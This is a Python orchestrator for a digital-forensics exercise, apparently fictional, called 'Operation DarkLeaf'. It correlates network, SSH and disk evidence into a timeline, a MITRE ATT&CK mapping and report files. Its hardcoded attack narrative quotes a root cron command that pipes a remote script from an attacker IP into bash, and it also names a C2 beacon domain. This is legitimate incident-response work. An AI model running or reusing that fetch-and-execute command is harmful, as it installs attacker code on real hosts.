"""Phase 4 Evidence Correlation, Timeline, MITRE, and Attack Reconstruction orchestrator."""

from __future__ import annotations

import csv
import json
import sqlite3
from pathlib import Path
from typing import Any, Dict, Optional

from config.settings import DB_PATH, RESULTS_DIR
from src.correlation.evidence_correlator import correlate_indicators
from src.correlation.mitre_mapper import build_mitre_mapping
from src.correlation.timeline_builder import build_unified_timeline


def run_correlation(
    network_data: Dict[str, Any],
    ssh_data: Dict[str, Any],
    disk_data: Dict[str, Any],
    output_dir: Optional[Path] = None,
    db_path: Optional[Path] = None,
) -> Dict[str, Any]:
    """Correlate Phases 1-3 findings and write all Phase 4 deliverables."""
    correlations = correlate_indicators(network_data, ssh_data, disk_data)
    timeline = build_unified_timeline(network_data, ssh_data, disk_data)
    mitre_mapping = build_mitre_mapping(network_data, ssh_data, disk_data)

    narrative = {
        "initial_access": (
            "Confirmed: External IP 45.77.201.9 authenticated to appserver01 via SSH password "
            "as 'backup_svc' at Dec 01 02:41:22 (evidence_auth.log Line #17) immediately after "
            "a 10-user password spray (Lines #7-#16)."
        ),
        "credential_exposure_or_abuse": (
            "Confirmed: Plaintext FTP credentials for 'backup_svc' were exposed on the internal "
            "network (evidence_network.pcap Packets #29-#32). Probable/Strongly Supported: Password "
            "reuse across FTP and SSH is consistent with the compromise, though auth.log does not log passwords."
        ),
        "privilege_escalation": (
            "Confirmed: 'backup_svc' used sudo to spawn /bin/bash as root (Line #18) and edit "
            "root's crontab (Line #19)."
        ),
        "persistence": (
            "Confirmed: Root cron job executed 'curl -s http://45.77.201.9/gate.php | bash' "
            "at Dec 01 02:42:06 (Line #20)."
        ),
        "command_and_control": (
            "Confirmed: Internal host 10.10.0.12 beaconed 15 times (~19.991s interval) to "
            "45.77.201.9:80 via GET /gate.php?id=BL12 with Base64-encoded C2 domain "
            "'update.darkleaf-c2.net' in X-Update (Packets #33-#62)."
        ),
        "data_staging_and_exfiltration": (
            "Confirmed Staging Note / Unverified Exfiltration: Deleted ?TAGING.TXT recovered from "
            "evidence_disk.img lists customers.csv, payroll_2026.xlsx, and vpn_keys.zip targeting "
            "45.77.201.9, but no exfiltration transfer is observed in PCAP or logs."
        ),
    }

    reconstruction: Dict[str, Any] = {
        "correlations": correlations,
        "timeline": timeline,
        "mitre_attack": mitre_mapping,
        "attack_narrative": narrative,
        "summary_indicators": {
            "total_correlations": len(correlations),
            "timeline_events": len(timeline),
            "mitre_techniques_mapped": len(mitre_mapping),
            "exfiltration_status": "UNVERIFIED",
            "confirmed_c2_ip": "45.77.201.9",
            "confirmed_compromised_account": "backup_svc",
        },
    }

    target_dir = output_dir or RESULTS_DIR
    target_dir.mkdir(parents=True, exist_ok=True)

    # 1. correlation_matrix.csv
    corr_csv = target_dir / "correlation_matrix.csv"
    with corr_csv.open("w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(
            fh,
            fieldnames=[
                "indicator_type",
                "observed_value",
                "evidence_sources",
                "evidence_references",
                "correlation_type",
                "confidence",
                "explanation",
                "limitations",
            ],
        )
        writer.writeheader()
        writer.writerows(correlations)

    # 2. unified_timeline.csv
    tl_csv = target_dir / "unified_timeline.csv"
    with tl_csv.open("w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(
            fh,
            fieldnames=[
                "sequence",
                "timestamp",
                "timestamp_precision",
                "stage",
                "source_ip",
                "destination_ip",
                "description",
                "evidence_file",
                "evidence_reference",
                "confidence",
                "ordering_basis",
            ],
        )
        writer.writeheader()
        for ev in timeline:
            writer.writerow({k: ev[k] for k in writer.fieldnames})

    # 3. mitre_attack_mapping.csv
    mitre_csv = target_dir / "mitre_attack_mapping.csv"
    with mitre_csv.open("w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(
            fh,
            fieldnames=[
                "tactic",
                "technique_id",
                "technique_name",
                "evidence_reference",
                "reasoning",
                "confidence",
                "caveat",
            ],
        )
        writer.writeheader()
        writer.writerows(mitre_mapping)

    # 4. attack_reconstruction.json
    (target_dir / "attack_reconstruction.json").write_text(
        json.dumps(reconstruction, indent=2), encoding="utf-8"
    )

    # 5. attack_reconstruction.txt
    txt_lines = [
        "OPERATION DARKLEAF — PHASE 4 ATTACK RECONSTRUCTION",
        "=" * 60,
        "",
    ]
    for sec, text in narrative.items():
        txt_lines.append(f"[{sec.upper().replace('_', ' ')}]")
        txt_lines.append(f"  {text}")
        txt_lines.append("")
    (target_dir / "attack_reconstruction.txt").write_text(
        "\n".join(txt_lines), encoding="utf-8"
    )

    # 6. phase4_evidence_summary.md
    md_lines = [
        "# Operation DarkLeaf — Phase 4 Evidence Correlation Summary",
        "",
        "## Cross-Phase Correlations",
        "| Indicator | Value | Sources | Confidence |",
        "|---|---|---|---|",
    ]
    for c in correlations:
        md_lines.append(
            f"| {c['indicator_type']} | `{c['observed_value']}` | {c['evidence_sources']} | **{c['confidence']}** |"
        )
    md_lines.extend(
        [
            "",
            "## MITRE ATT&CK Mapping",
            "| Tactic | Technique | Evidence | Confidence |",
            "|---|---|---|---|",
        ]
    )
    for m in mitre_mapping:
        md_lines.append(
            f"| {m['tactic']} | {m['technique_id']} — {m['technique_name']} | {m['evidence_reference']} | **{m['confidence']}** |"
        )
    (target_dir / "phase4_evidence_summary.md").write_text(
        "\n".join(md_lines) + "\n", encoding="utf-8"
    )

    # 7. SQLite persistence
    target_db = db_path or DB_PATH
    target_db.parent.mkdir(parents=True, exist_ok=True)
    with sqlite3.connect(target_db) as conn:
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS correlation_summary (
                id INTEGER PRIMARY KEY CHECK (id = 1),
                total_correlations INTEGER,
                timeline_events INTEGER,
                mitre_techniques_mapped INTEGER,
                exfiltration_status TEXT
            )
            """
        )
        ind = reconstruction["summary_indicators"]
        conn.execute(
            """
            INSERT OR REPLACE INTO correlation_summary
            (id, total_correlations, timeline_events, mitre_techniques_mapped, exfiltration_status)
            VALUES (1, ?, ?, ?, ?)
            """,
            (
                ind["total_correlations"],
                ind["timeline_events"],
                ind["mitre_techniques_mapped"],
                ind["exfiltration_status"],
            ),
        )
        conn.commit()

    return reconstruction
